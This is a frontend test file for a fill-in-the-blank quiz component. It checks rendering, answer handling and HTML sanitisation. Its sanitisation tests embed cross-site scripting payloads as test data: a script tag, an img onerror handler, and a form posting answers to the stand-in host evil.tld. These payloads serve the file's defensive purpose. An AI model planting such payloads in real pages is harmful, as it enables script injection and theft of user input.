import { cleanup, render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, describe, expect, it, vi } from 'vitest';
import TextBlank from '@/components/reading/primitives/TextBlank';

afterEach(cleanup);

const payload = (over = {}) => ({
  primitive: 'text_blank',
  prompt: 'The bridge was built from (b1) in 1901.',
  blanks: [{ id: 'b1', correct_answers: ['granite'] }],
  ...over,
});

describe('TextBlank rendering', () => {
  it('renders the prompt text around an input for each blank', () => {
    render(<TextBlank payload={payload()} value={{}} onChange={() => {}} questionNumber={1} />);

    expect(screen.getByText(/The bridge was built from/)).toBeTruthy();
    expect(screen.getAllByRole('textbox')).toHaveLength(1);
  });

  it('shows the saved answer when one exists', () => {
    render(
      <TextBlank
        payload={payload()}
        value={{ primitive: 'text_blank', blanks: { b1: 'granite' } }}
        onChange={() => {}}
        questionNumber={1}
      />,
    );
    expect(screen.getByRole('textbox').value).toBe('granite');
  });

  it('emits the answer shape the grader expects', async () => {
    const onChange = vi.fn();
    render(<TextBlank payload={payload()} value={{}} onChange={onChange} questionNumber={1} />);

    await userEvent.type(screen.getByRole('textbox'), 'g');

    // gradeQuestion() discriminates on `primitive` and reads `blanks`.
    expect(onChange).toHaveBeenCalledWith({
      primitive: 'text_blank',
      blanks: { b1: 'g' },
    });
  });

  it('does not accept input once the attempt is closed', async () => {
    const onChange = vi.fn();
    render(
      <TextBlank payload={payload()} value={{}} onChange={onChange} disabled questionNumber={1} />,
    );

    const input = screen.getByRole('textbox');
    expect(input.disabled).toBe(true);
    await userEvent.type(input, 'late');
    expect(onChange).not.toHaveBeenCalled();
  });

  it('renders an image embedded in the prompt', () => {
    const { container } = render(
      <TextBlank
        payload={payload({
          prompt: 'Study <img src="https://res.cloudinary.com/demo/chart.png" alt="chart"> then fill (b1).',
        })}
        value={{}}
        onChange={() => {}}
        questionNumber={1}
      />,
    );

    const img = container.querySelector('img');
    expect(img?.getAttribute('src')).toBe('https://res.cloudinary.com/demo/chart.png');
  });
});

describe('TextBlank does not execute authored markup', () => {
  it('strips a script tag smuggled into a prompt', () => {
    const { container } = render(
      <TextBlank
        payload={payload({ prompt: 'Fill (b1)<script>window.__pwned = true;</script>' })}
        value={{}}
        onChange={() => {}}
        questionNumber={1}
      />,
    );

    expect(container.querySelector('script')).toBeNull();
    expect(window.__pwned).toBeUndefined();
  });

  it('strips an inline event handler', () => {
    const { container } = render(
      <TextBlank
        payload={payload({ prompt: '<img src=x onerror="window.__pwned = true"> (b1)' })}
        value={{}}
        onChange={() => {}}
        questionNumber={1}
      />,
    );

    // This line is treated as a notes heading, so React escapes it to text
    // rather than DOMPurify stripping it. Both outcomes are inert; assert the
    // property that matters — no live element, no handler, nothing ran.
    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('[onerror]')).toBeNull();
    expect(window.__pwned).toBeUndefined();
  });

  it('strips a form that would post answers elsewhere', () => {
    const { container } = render(
      <TextBlank
        payload={payload({
          prompt: '<form action="https://evil.tld" id="exfil"></form> Fill (b1)',
        })}
        value={{}}
        onChange={() => {}}
        questionNumber={1}
      />,
    );

    expect(container.querySelector('#exfil')).toBeNull();
  });
});
